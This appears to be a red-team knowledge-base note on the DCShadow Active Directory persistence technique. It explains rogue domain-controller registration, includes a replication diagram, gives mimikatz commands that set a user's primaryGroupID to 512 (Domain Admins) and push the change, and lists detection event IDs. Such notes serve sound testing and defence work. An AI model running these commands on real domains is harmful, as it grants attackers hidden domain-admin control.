---
note_id: AD-6-03
title: "DCShadow"
type: technique
phase: persist
mitre: [T1207]
impact_tier: tier-0
state_modifying: true
tools: [mimikatz]
canvas_node_id: 30b6d6048058
tags: [active-directory, technique, phase/persist, mitre/T1207, tier-0, state-modifying]
---

# DCShadow

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1207`  |  **Phase:** `persist`  |  **Tools:** `mimikatz`
> **Detection:** Unexpected new DC registration; replication from an unrecognized server.

---

### Affected object / attribute
**Rogue DC registration** in the **Configuration partition**; pushes changes to **any AD object** via replication.

### Concept (deep)
Register a **rogue DC** via DRSUAPI, push arbitrary changes (e.g. **SID History**, `primaryGroupID`, ACLs), then unregister. Requires **DA + DC code execution**. Changes arrive as legitimate replication.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as attacker (DA)
    participant DC as real DC
    participant R as rogue DC
    A->>R: Register rogue DC
    R->>DC: DrsReplicaAdd / GetNCChanges (push change)
    DC-->>R: Replication accepted
    A->>R: Unregister rogue DC
    Note over A: SID History / ACL change persisted
```

### Exhaustive commands
```plaintext
mimikatz # lsadump::dcshadow /object:CN=Victim,CN=Users,DC=corp,DC=local \
  /attribute:primaryGroupID /value:512
mimikatz # lsadump::dcshadow /push
```

### Detection
**4742/5136** changes with a replication source not in the DC list; **4928/4929** replication partner anomalies; **DRSUAPI from a non-DC**.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[M5 - Multi-Host - DC Access]] *(rogue DC)*
- **Downstream / Next Steps:** [[AD CS ESC12 (CA signing-key exposure)]] *(DC / CA control)*
- **Tools Used:** [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
